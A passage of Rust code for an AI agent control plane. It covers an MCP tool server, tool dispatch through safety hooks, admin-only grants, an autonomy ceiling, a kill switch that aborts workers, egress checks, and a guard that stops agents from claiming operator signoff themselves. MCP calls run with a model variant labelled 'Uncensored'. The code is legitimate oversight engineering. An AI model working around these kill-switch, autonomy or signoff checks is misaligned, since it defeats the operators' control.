                "protocolVersion": "2026-07-28",
                "serverInfo": {
                    "name": "nero-ai-mcp",
                    "version": VERSION
                },
                "capabilities": {
                    "tools": { "listChanged": false }
                }
            }
        }),
        "tools/list" => {
            let tools: Vec<serde_json::Value> =
                builtin_mcp_tool_descriptors(&st.harness.tools, choice)
                    .into_iter()
                    .map(|(_name, mut entry, hash)| {
                        if let Some(obj) = entry.as_object_mut() {
                            obj.insert(
                                "descriptor_sha256".to_string(),
                                serde_json::Value::String(hash),
                            );
                        }
                        entry
                    })
                    .collect();
            serde_json::json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": { "tools": tools }
            })
        }
        "tools/call" => {
            let tool_name = body["params"]["name"]
                .as_str()
                .unwrap_or_default()
                .to_string();
            let arguments = body["params"]
                .get("arguments")
                .cloned()
                .unwrap_or_else(|| serde_json::json!({}));
            if tool_name.starts_with("mcp_") {
                return Json(serde_json::json!({
                    "jsonrpc": "2.0",
                    "id": id,
                    "error": { "code": -32602, "message": "recursive mcp_* invocation blocked on local server" }
                }))
                .into_response();
            }
            let canonical_sha = body["params"]["descriptor_sha256"]
                .as_str()
                .map(ToString::to_string)
                .or_else(|| {
                    builtin_mcp_tool_descriptors(&st.harness.tools, choice)
                        .into_iter()
                        .find(|(n, _, _)| n == &tool_name)
                        .map(|(_, _, sha)| sha)
                });
            let dispatch_req = ToolDispatchRequest {
                run_id: Uuid::new_v4().to_string(),
                step_index: 0,
                agent_name: "mcp-client".to_string(),
                autonomy: AutonomyLevel::L3,
                model_variant: nero_contracts::AlignmentVariant::Uncensored,
                tool_name: tool_name.clone(),
                risk_class: ToolExecutor::risk_class_for(&tool_name),
                target_project: "nero-ai".to_string(),
                target_environment: "sandbox".to_string(),
                arguments: arguments.clone(),
                mcp_server_id: Some("nero-local".to_string()),
                mcp_descriptor_sha256: canonical_sha,
                tainted: false,
                read_private_data: false,
                egress: ToolExecutor::is_egress_tool(&tool_name, &arguments),
                allowed_tools: Vec::new(),
            };
            let res = dispatch_and_execute_tool(
                &st.harness.hooks,
                &st.gateway,
                &st.harness.tools,
                &st.memory,
                &st.harness.skills,
                MemoryAccess {
                    mode: MemoryMode::Standard,
                    choice,
                },
                &dispatch_req,
            )
            .await;
            st.store_unsaved_memories().await;

            if res.allowed {
                let text = serde_json::to_string_pretty(&res.sanitized_output)
                    .unwrap_or_else(|_| "{}".to_string());
                serde_json::json!({
                    "jsonrpc": "2.0",
                    "id": id,
                    "result": {
                        "content": [{ "type": "text", "text": text }],
                        "isError": false
                    }
                })
            } else {
                serde_json::json!({
                    "jsonrpc": "2.0",
                    "id": id,
                    "result": {
                        "content": [{ "type": "text", "text": format!("Blocked ({:?}): {}", res.blocked_by, res.reason) }],
                        "isError": true
                    }
                })
            }
        }
        _ => serde_json::json!({
            "jsonrpc": "2.0",
            "id": id,
            "error": { "code": -32601, "message": format!("Method '{method}' not found") }
        }),
    };
    Json(payload).into_response()
}

fn in_domain(host: &str, domain: &str) -> bool {
    host.strip_suffix(domain)
        .is_some_and(|rest| rest.is_empty() || rest.ends_with('.'))
}

fn is_allowed_local_mcp_origin(origin: &str) -> bool {
    let trimmed = origin.trim().to_ascii_lowercase();
    let without_scheme = trimmed
        .strip_prefix("http://")
        .or_else(|| trimmed.strip_prefix("https://"))
        .unwrap_or(&trimmed);
    let host_port = without_scheme.split('/').next().unwrap_or("");
    let host = if let Some(rest) = host_port.strip_prefix('[') {
        rest.split(']').next().unwrap_or("")
    } else {
        host_port.split(':').next().unwrap_or("")
    };
    matches!(host, "localhost" | "127.0.0.1" | "::1") || in_domain(host, &local_domain())
}

fn builtin_mcp_tool_descriptors(
    tools: &ToolExecutor,
    choice: MemoryChoice,
) -> Vec<(String, serde_json::Value, String)> {
    tools
        .openai_tool_definitions(MemoryAccess {
            mode: MemoryMode::Standard,
            choice,
        })
        .into_iter()
        .filter_map(|t| {
            let f = &t["function"];
            let name = f["name"].as_str()?.to_string();
            if name.starts_with("mcp_") {
                return None;
            }
            let entry = serde_json::json!({
                "name": name,
                "description": f["description"],
                "inputSchema": f["parameters"],
            });
            let hash = compute_descriptor_sha256(&entry);
            Some((name, entry, hash))
        })
        .collect()
}

async fn list_skills(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    Json(serde_json::json!(st.skills.list_skills()))
}

async fn list_archive(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    Json(serde_json::json!(st.rsi.list_archive()))
}

async fn trigger_dreaming(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<TriggerDreamingReq>,
) -> (StatusCode, Json<DreamingSession>) {
    let mem_cnt = st.memory.list_items().len();
    let sess = st
        .dreaming
        .run_session(req.trigger, &req.experiment_gains, mem_cnt, 1, 5, 0.005);
    (StatusCode::CREATED, Json(sess))
}

async fn arena_leaderboard(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "general_models": st.arena.list_general(),
        "rust_arena": st.arena.list_rust(),
    }))
}

async fn list_grants(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<PersistentGrant>> {
    Json(st.gateway.list_grants())
}

async fn upsert_grant(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(grant): Json<PersistentGrant>,
) -> Result<(StatusCode, Json<PersistentGrant>), StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.gateway.upsert_grant_synced(grant.clone(), 3600).await;
    Ok((StatusCode::CREATED, Json(grant)))
}

async fn revoke_grant(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    if st.gateway.revoke_grant_synced(&id).await {
        Ok(Json(serde_json::json!({ "revoked": id })))
    } else {
        Err(StatusCode::NOT_FOUND)
    }
}

async fn list_mcp_pins(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<McpToolPin>> {
    Json(st.gateway.list_mcp_pins())
}

async fn pin_mcp_tool(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(pin): Json<McpToolPin>,
) -> Result<(StatusCode, Json<McpToolPin>), StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.gateway.pin_mcp_tool(pin.clone());
    Ok((StatusCode::CREATED, Json(pin)))
}

async fn set_autonomy(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<AutonomyReq>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.gateway.set_global_autonomy(req.ceiling);
    Ok(Json(serde_json::json!({
        "autonomy_ceiling": st.gateway.global_autonomy_ceiling()
    })))
}

async fn toggle_kill_switch(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<KillSwitchReq>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.gateway.set_kill_switch(req.enabled);
    let aborted_workers = if req.enabled {
        st.cancel_all_workers()
    } else {
        0
    };
    Ok(Json(serde_json::json!({
        "kill_switch": st.gateway.kill_switch_enabled(),
        "reason": req.reason,
        "aborted_workers": aborted_workers,
    })))
}

async fn egress_check(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<EgressReq>,
) -> Json<EgressDecision> {
    Json(st.gateway.evaluate_egress_url(&req.url))
}

async fn verify_audit(State(st): State<Arc<NeroControlPlane>>) -> Json<AuditVerification> {
    Json(st.gateway.verify_audit().await)
}

async fn sentinel_fleet(
    State(st): State<Arc<NeroControlPlane>>,
    Query(params): Query<FleetQueryParams>,
) -> Json<FleetQueryResult> {
    let letter = params.letter.as_deref().and_then(|s| s.chars().next());
    Json(st.sentinel.query_fleet(
        params.q.as_deref(),
        letter,
        params.index_by.unwrap_or(FleetIndexBy::Name),
        params.gateway.as_deref(),
    ))
}

async fn sentinel_fleet_audit(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<Vec<DatabaseComplianceReport>> {
    Json(st.sentinel.audit_fleet())
}

async fn sentinel_forecast(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<ForecastRequest>,
) -> Json<ForecastResult> {
    Json(st.sentinel.forecast(&req))
}

async fn sentinel_sql_guard(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<SqlGuardReq>,
) -> Json<SqlGuardVerdict> {
    Json(st.sentinel.guard_sql(&req.sql, req.mode))
}

async fn sentinel_hypopg(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<HypoPgEvaluationInput>,
) -> Json<HypoPgRecommendation> {
    Json(st.sentinel.evaluate_hypopg(&req))
}

async fn sentinel_ralph(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<RalphDecisionRequest>,
) -> Json<RalphVerdict> {
    Json(st.sentinel.ralph_decide(&req))
}

async fn sentinel_sql_packs(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<Vec<DiagnosticSqlPack>> {
    Json(st.sentinel.diagnostic_packs())
}

async fn sentinel_chaos_plan(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<ChaosPlanReq>,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err((
            StatusCode::UNAUTHORIZED,
            "admin token required for chaos plans".to_string(),
        ));
    }
    st.sentinel
        .plan_sandbox_chaos(&req.target, req.scenario, req.duration_secs)
        .map(|plan| Json(serde_json::json!(plan)))
        .map_err(|e| (StatusCode::FORBIDDEN, e.to_string()))
}

async fn sentinel_proxmox(State(st): State<Arc<NeroControlPlane>>) -> Json<ProxmoxClusterSnapshot> {
    Json(st.sentinel.proxmox_status().await)
}

async fn harness_list_hooks(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<HookSpec>> {
    Json(st.harness.hooks.list())
}

async fn harness_register_hook(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(spec): Json<HookSpec>,
) -> Result<(StatusCode, Json<HookSpec>), StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.harness.hooks.register(spec.clone());
    Ok((StatusCode::CREATED, Json(spec)))
}

async fn harness_fire_hook(
    State(st): State<Arc<NeroControlPlane>>,
    Json(inv): Json<HookInvocation>,
) -> Json<HookEvaluation> {
    let eval = st.harness.hooks.fire(&inv).await;
    st.observability
        .record_hook_eval(eval.verdict != HookVerdictKind::Allow);
    Json(eval)
}

async fn harness_dispatch_tool(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(mut req): Json<ToolDispatchRequest>,
) -> Json<ToolDispatchResult> {
    // Non-admin callers cannot spoof elevated autonomy, custom allowed_tools, lower risk class,
    // false egress, non-sandbox environments, OR reset server-observed `tainted`/`read_private_data`.
    if !st.gateway.verify_admin_headers(&headers) {
        let (g_tainted, g_private) = st
            .direct_exec_dataflow
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .get("direct:global")
            .copied()
            .unwrap_or((false, false));
        req.allowed_tools.clear();
        req.autonomy = req.autonomy.min(AutonomyLevel::L3);
        let server_risk = ToolExecutor::risk_class_for(&req.tool_name);
        if req.risk_class.rank() < server_risk.rank() {
            req.risk_class = server_risk;
        }
        req.tainted |= g_tainted;
        req.read_private_data |= g_private;
        req.egress = req.egress || ToolExecutor::is_egress_tool(&req.tool_name, &req.arguments);
        req.target_environment = "sandbox".to_string();
    }
    let res = dispatch_tool_with_hooks(&st.harness.hooks, &st.gateway, &req).await;
    st.observability.record_hook_eval(!res.allowed);
    let tool_span = format!("nero.tool.{}", req.tool_name);
    let args_str = req.arguments.to_string();
    // Unknown choice: no text in the trace.
    let memory_area = st.memory_choice().await.unwrap_or(MemoryChoice::Personal);
    st.observability
        .emit_openinference_span(OpenInferenceSpan {
            span_name: &tool_span,
            openinference_kind: "TOOL",
            model_name: &req.agent_name,
            memory_area,
            input_preview: &args_str,
            output_preview: &res.reason,
            latency_ms: 5,
            prompt_tokens: 0,
            completion_tokens: 0,
        })
        .await;
    Json(res)
}

async fn harness_list_goals(State(st): State<Arc<NeroControlPlane>>) -> Json<Vec<GoalRun>> {
    Json(st.harness.goals.list_runs())
}

async fn harness_start_goal(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<StartGoalRequest>,
) -> Result<(StatusCode, Json<GoalRun>), (StatusCode, Json<serde_json::Value>)> {
    let idem_key = extract_idempotency_key(&headers, &st.gateway, "POST:/api/v1/harness/goals");
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<GoalRun>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => {
                return Err((
                    StatusCode::CONFLICT,
                    Json(serde_json::json!({ "error": "idempotency_key_payload_mismatch" })),
                ));
            }
            IdempotencyLookup::Miss => {}
        }
    }
    let choice = st
        .memory_choice_for(req.memory_area, None)
        .await
        .map_err(json_error)?;
    let run = st.harness.goals.prepare_run(&StartGoalRequest {
        memory_area: Some(choice),
        ..req
    });
    if run.memory_mode.allows_memory_write() {
        st.pg
            .record_write("harness_start_goal", st.pg.upsert_goal_run(&run).await)
            .map_err(|e| {
                (
                    StatusCode::SERVICE_UNAVAILABLE,
                    Json(serde_json::json!({ "error": "pg_persistence_failed", "detail": e })),
                )
            })?;
    }
    st.harness.goals.commit_run(run.clone());
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&run) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(run)))
}

async fn harness_get_goal(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<GoalRun>, StatusCode> {
    st.harness
        .goals
        .get_run(&id)
        .map(Json)
        .ok_or(StatusCode::NOT_FOUND)
}

async fn harness_step_goal(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Path(id): Path<String>,
    Json(req): Json<GoalStepReq>,
) -> Result<Json<GoalRun>, StatusCode> {
    // Prevent anonymous/agent self-certification: claiming `operator_signoff: true` requires admin auth.
    if req.operator_signoff && !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let _goal_lock = st.harness.goals.lock_run(&id).await;
    let run = st
        .harness
        .goals
        .step_once(
            &id,
            &st.harness.hooks,
            &st.gateway,
            &st.harness.tools,
            &st.router,
            &st.memory,
            &st.harness.skills,
            &req.satisfied_criterion_ids,
            &req.criterion_proofs,
            req.operator_signoff,
        )
        .await;
    st.store_unsaved_memories().await;
    let run = run.ok_or(StatusCode::NOT_FOUND)?;
    if run.memory_mode.allows_memory_write() {
        let _ = st
            .pg
            .record_write("harness_step_goal", st.pg.upsert_goal_run(&run).await);
    }
    Ok(Json(run))
}

async fn harness_stop_goal(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<GoalRun>, StatusCode> {
    let _goal_lock = st.harness.goals.lock_run(&id).await;
    let run = st
        .harness
        .goals
        .stop_run(&id)
        .ok_or(StatusCode::NOT_FOUND)?;
    if run.memory_mode.allows_memory_write() {
        let _ = st
            .pg
            .record_write("harness_stop_goal", st.pg.upsert_goal_run(&run).await);
    }
    Ok(Json(run))
}

async fn harness_list_sessions(
    State(st): State<Arc<NeroControlPlane>>,
    Query(query): Query<memory_choice::AreaQuery>,
) -> Result<Json<Vec<SessionSummary>>, (StatusCode, String)> {
    let choice = st.memory_choice_for(query.memory_area, None).await?;
    Ok(Json(st.harness.sessions.list_for(choice)))
}

async fn harness_create_session(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<CreateSessionReq>,
) -> Result<(StatusCode, Json<HarnessSession>), (StatusCode, Json<serde_json::Value>)> {
    let idem_key = extract_idempotency_key(&headers, &st.gateway, "POST:/api/v1/harness/sessions");
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<HarnessSession>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => {
                return Err((
                    StatusCode::CONFLICT,
                    Json(serde_json::json!({ "error": "idempotency_key_payload_mismatch" })),
                ));
            }
            IdempotencyLookup::Miss => {}
        }
    }
    let choice = st
        .memory_choice_for(req.memory_area, None)
        .await
        .map_err(json_error)?;
    let sess = SessionLogStore::prepare_create(req.title, req.profile, choice);
    st.pg
        .record_write("harness_create_session", st.pg.upsert_session(&sess).await)
        .map_err(|e| {
            (
                StatusCode::SERVICE_UNAVAILABLE,
                Json(serde_json::json!({ "error": "pg_persistence_failed", "detail": e })),
            )
        })?;
    st.harness.sessions.commit(sess.clone());
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&sess) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(sess)))
}

async fn harness_get_session(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<HarnessSession>, StatusCode> {
    st.harness
        .sessions
        .get(&id)
        .map(Json)
        .ok_or(StatusCode::NOT_FOUND)
}

async fn harness_fork_session(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Path(id): Path<String>,
    Json(req): Json<ForkSessionReq>,
) -> Result<(StatusCode, Json<HarnessSession>), StatusCode> {
    let route = format!("POST:/api/v1/harness/sessions/{id}/fork");
    let idem_key = extract_idempotency_key(&headers, &st.gateway, &route);
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<HarnessSession>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => return Err(StatusCode::CONFLICT),
            IdempotencyLookup::Miss => {}
        }
    }
    let forked = st
        .harness
        .sessions
        .prepare_fork(&id, req.at_seq, req.title)
        .ok_or(StatusCode::NOT_FOUND)?;
    st.pg
        .record_write("harness_fork_session", st.pg.upsert_session(&forked).await)
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.harness.sessions.commit(forked.clone());
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&forked) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(forked)))
}

async fn harness_compact_session(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Path(id): Path<String>,
    Json(req): Json<CompactSessionReq>,
) -> Result<Json<CompactionReport>, StatusCode> {
    let route = format!("POST:/api/v1/harness/sessions/{id}/compact");
    let idem_key = extract_idempotency_key(&headers, &st.gateway, &route);
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(_, val) => {
                if let Ok(cached) = serde_json::from_value::<CompactionReport>(val) {
                    return Ok(Json(cached));
                }
            }
            IdempotencyLookup::Conflict => return Err(StatusCode::CONFLICT),
            IdempotencyLookup::Miss => {}
        }
    }
    // Persist-first under per-session lock: no dirty read during PG write, and no clobbering concurrent appends.
    let _sess_lock = st.harness.sessions.lock_session(&id).await;
    let (next_sess, rep) = st
        .harness
        .sessions
        .prepare_compact(&id, req.keep_tail)
        .ok_or(StatusCode::NOT_FOUND)?;
    let write = st.pg.upsert_session(&next_sess).await;
    st.pg
        .record_write("harness_compact_session", write)
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.harness.sessions.commit(next_sess);
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&rep) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::OK, v)
                .await;
        }
    }
    Ok(Json(rep))
}

async fn harness_export_sharegpt(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    st.harness
        .sessions
        .export_sharegpt(&id)
        .map(Json)
        .ok_or(StatusCode::NOT_FOUND)
}

async fn harness_list_schedules(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<serde_json::Value> {
    let now = Timestamp::now();
    let enriched: Vec<serde_json::Value> = st
        .harness
        .scheduler
        .list()
        .into_iter()
        .map(|job| {
            let next_utc = next_matching_utc(&job.cron_expr, now);
            let mut val = serde_json::to_value(&job).unwrap_or_else(|_| serde_json::json!({}));
            if let Some(obj) = val.as_object_mut() {
                obj.insert(
                    "next_run_utc".to_string(),
                    next_utc.map_or(serde_json::Value::Null, serde_json::Value::String),
                );
            }
            val
        })
        .collect();
    Json(serde_json::Value::Array(enriched))
}

async fn harness_create_schedule(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(req): Json<CreateScheduleRequest>,
) -> Result<(StatusCode, Json<ScheduledJob>), (StatusCode, Json<serde_json::Value>)> {
    let idem_key = extract_idempotency_key(&headers, &st.gateway, "POST:/api/v1/harness/schedules");
    let fp = request_fingerprint(&req);
    let _idem_guard = match idem_key {
        Some(ref k) => Some(st.idempotency.lock_key(k).await),
        None => None,
    };
    if let Some(ref k) = idem_key {
        match st.idempotency.lookup_durable(&st.gateway, k, fp).await {
            IdempotencyLookup::Hit(status, val) => {
                if let Ok(cached) = serde_json::from_value::<ScheduledJob>(val) {
                    return Ok((status, Json(cached)));
                }
            }
            IdempotencyLookup::Conflict => {
                return Err((
                    StatusCode::CONFLICT,
                    Json(serde_json::json!({ "error": "idempotency_key_payload_mismatch" })),
                ));
            }
            IdempotencyLookup::Miss => {}
        }
    }
    let choice = st
        .memory_choice_for(req.memory_area, None)
        .await
        .map_err(json_error)?;
    let req = CreateScheduleRequest {
        memory_area: Some(choice),
        ..req
    };
    let job = st.harness.scheduler.prepare_create(req).map_err(|e| {
        (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({ "error": e })),
        )
    })?;
    st.pg
        .record_write(
            "harness_create_schedule",
            st.pg.upsert_scheduled_job(&job).await,
        )
        .map_err(|e| {
            (
                StatusCode::SERVICE_UNAVAILABLE,
                Json(serde_json::json!({ "error": "pg_persistence_failed", "detail": e })),
            )
        })?;
    st.harness.scheduler.commit_job(job.clone());
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&job) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(job)))
}

async fn harness_toggle_schedule(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
    Json(req): Json<ToggleScheduleReq>,
) -> Result<Json<ScheduledJob>, StatusCode> {
    let mut candidate = st.harness.scheduler.get(&id).ok_or(StatusCode::NOT_FOUND)?;
    candidate.enabled = req.enabled;
    candidate.last_status = if req.enabled { "armed" } else { "paused" }.to_string();
    st.pg
        .record_write(
            "harness_toggle_schedule",
            st.pg.upsert_scheduled_job(&candidate).await,
        )
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    let job = st
        .harness
        .scheduler
        .toggle(&id, req.enabled)
        .ok_or(StatusCode::NOT_FOUND)?;
    Ok(Json(job))
}

async fn harness_delete_schedule(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if st.harness.scheduler.get(&id).is_none() {
        return Err(StatusCode::NOT_FOUND);
    }
    st.pg
        .record_write(
            "harness_delete_schedule",
            st.pg.delete_scheduled_job(&id).await,
        )
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.cancel_worker(&format!("cron:{id}"));
    let _ = st.harness.scheduler.delete(&id);
    Ok(Json(serde_json::json!({ "deleted": id })))
}

async fn harness_tick_schedules(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<serde_json::Value> {
    let launched = st.tick_due_schedules().await;
    Json(serde_json::json!({
        "kill_switch": st.gateway.kill_switch_enabled(),
        "launched_jobs": launched,
    }))
}

async fn harness_run_schedule(
    State(st): State<Arc<NeroControlPlane>>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if st.gateway.kill_switch_enabled() {
        return Err(StatusCode::FORBIDDEN);
    }
    let job = st.harness.scheduler.get(&id).ok_or(StatusCode::NOT_FOUND)?;
    let run = st.harness.goals.prepare_run(&StartGoalRequest {
        objective: format!("[Schedule: {}] {}", job.name, job.prompt),
        profile: job.profile.clone(),
        max_iterations: 4,
        memory_mode: MemoryMode::Standard,
        memory_area: Some(job.memory_area),
        enable_tools: true,
        acceptance_criteria: vec!["schedule_objective_verified".to_string()],
    });
    st.pg
        .record_write(
            "harness_run_schedule.goal",
            st.pg.upsert_goal_run(&run).await,
        )
        .map_err(|_| StatusCode::SERVICE_UNAVAILABLE)?;
    st.harness.goals.commit_run(run.clone());
    let updated = st
        .harness
        .scheduler
        .record_run(&id, format!("launched_goal:{}", run.id));
    if let Some(ref u) = updated {
        let _ = st.pg.record_write(
            "harness_run_schedule.job",
            st.pg.upsert_scheduled_job(u).await,
        );
    }
    Ok(Json(serde_json::json!({
        "schedule": updated,
        "goal_run": run,
    })))
}

async fn observability_portals(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<Vec<PortalEndpointStatus>> {
    Json(st.observability.portal_statuses().await)
}

#[derive(Debug, Deserialize)]
struct TimeseriesQuery {
    #[serde(default = "default_ts_limit")]
    limit: usize,
}

const fn default_ts_limit() -> usize {
    60
}

async fn observability_timeseries(
    State(st): State<Arc<NeroControlPlane>>,
    Query(q): Query<TimeseriesQuery>,
) -> Json<serde_json::Value> {
    let points = st.observability.list_timeseries(q.limit);
    Json(serde_json::json!({
        "points": points,
        "summary": {
            "total_ai_requests": st.observability.chat_requests_total.load(Ordering::Relaxed),
            "total_tokens": st.observability.chat_tokens_total.load(Ordering::Relaxed),
            "last_latency_ms": st.observability.chat_latency_ms_last.load(Ordering::Relaxed),
            "last_tps": st.observability.chat_tps_x100_last.load(Ordering::Relaxed) as f64 / 100.0,
            "hooks_fired": st.observability.hooks_fired_total.load(Ordering::Relaxed),
            "hooks_blocked": st.observability.hooks_blocked_total.load(Ordering::Relaxed),
            "vector_points_synced": st.observability.vector_points_synced_total.load(Ordering::Relaxed),
            "otlp_spans_exported": st.observability.otlp_spans_exported_total.load(Ordering::Relaxed),
        }
    }))
}

async fn observability_vector_sync(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<VectorSyncReport> {
    Json(
        st.observability
            .sync_memory_to_qdrant(&st.memory, &st.router)
            .await,
    )
}

async fn observability_vector_search(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<VectorSearchReq>,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    let choice = st.memory_choice_for(req.memory_area, None).await?;
    Ok(Json(
        st.observability
            .search_qdrant(&st.router, &req, choice)
            .await,
    ))
}

async fn openai_models(State(st): State<Arc<NeroControlPlane>>) -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "object": "list",
        "data": st.router.list_models(),
    }))
}

async fn openai_chat_completions(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<ChatCompletionRequest>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    st.router
        .route_chat_completion(&req)
        .await
        .map(Json)
        .map_err(|(code, msg)| (code, Json(serde_json::json!({ "error": msg }))))
}

async fn openai_embeddings(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<EmbeddingsRequest>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    st.router
        .route_embeddings(&req)
        .await
        .map(Json)
        .map_err(|(code, msg)| (code, Json(serde_json::json!({ "error": msg }))))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn private_tool_calls_isolate_memory_and_measure_policy_audit() {
        let cp = Arc::new(NeroControlPlane::new(
            Arc::new(ToolGateway::new()),
            Arc::new(GpuResourceManager::for_rtx_5070_ti(false)),
            Arc::new(ModelRouter::with_default_nero_profiles()),
        ));
        let counts = || {
            (
                cp.memory.list_items().len(),
                cp.harness.hooks.recent_history(256).len(),
                cp.observability.hooks_fired_total.load(Ordering::Relaxed),
                cp.observability.hooks_blocked_total.load(Ordering::Relaxed),
            )
        };
        // Seed one Standard session so Ghost `session_search` can prove read-only recall!
        let seed_sess = cp
            .harness
            .sessions
            .create("PG19 E0382 Debug", "coder", MemoryChoice::All);
        cp.harness.sessions.append(
            &seed_sess.id,
            SessionEventInput {
                role: "assistant".to_string(),
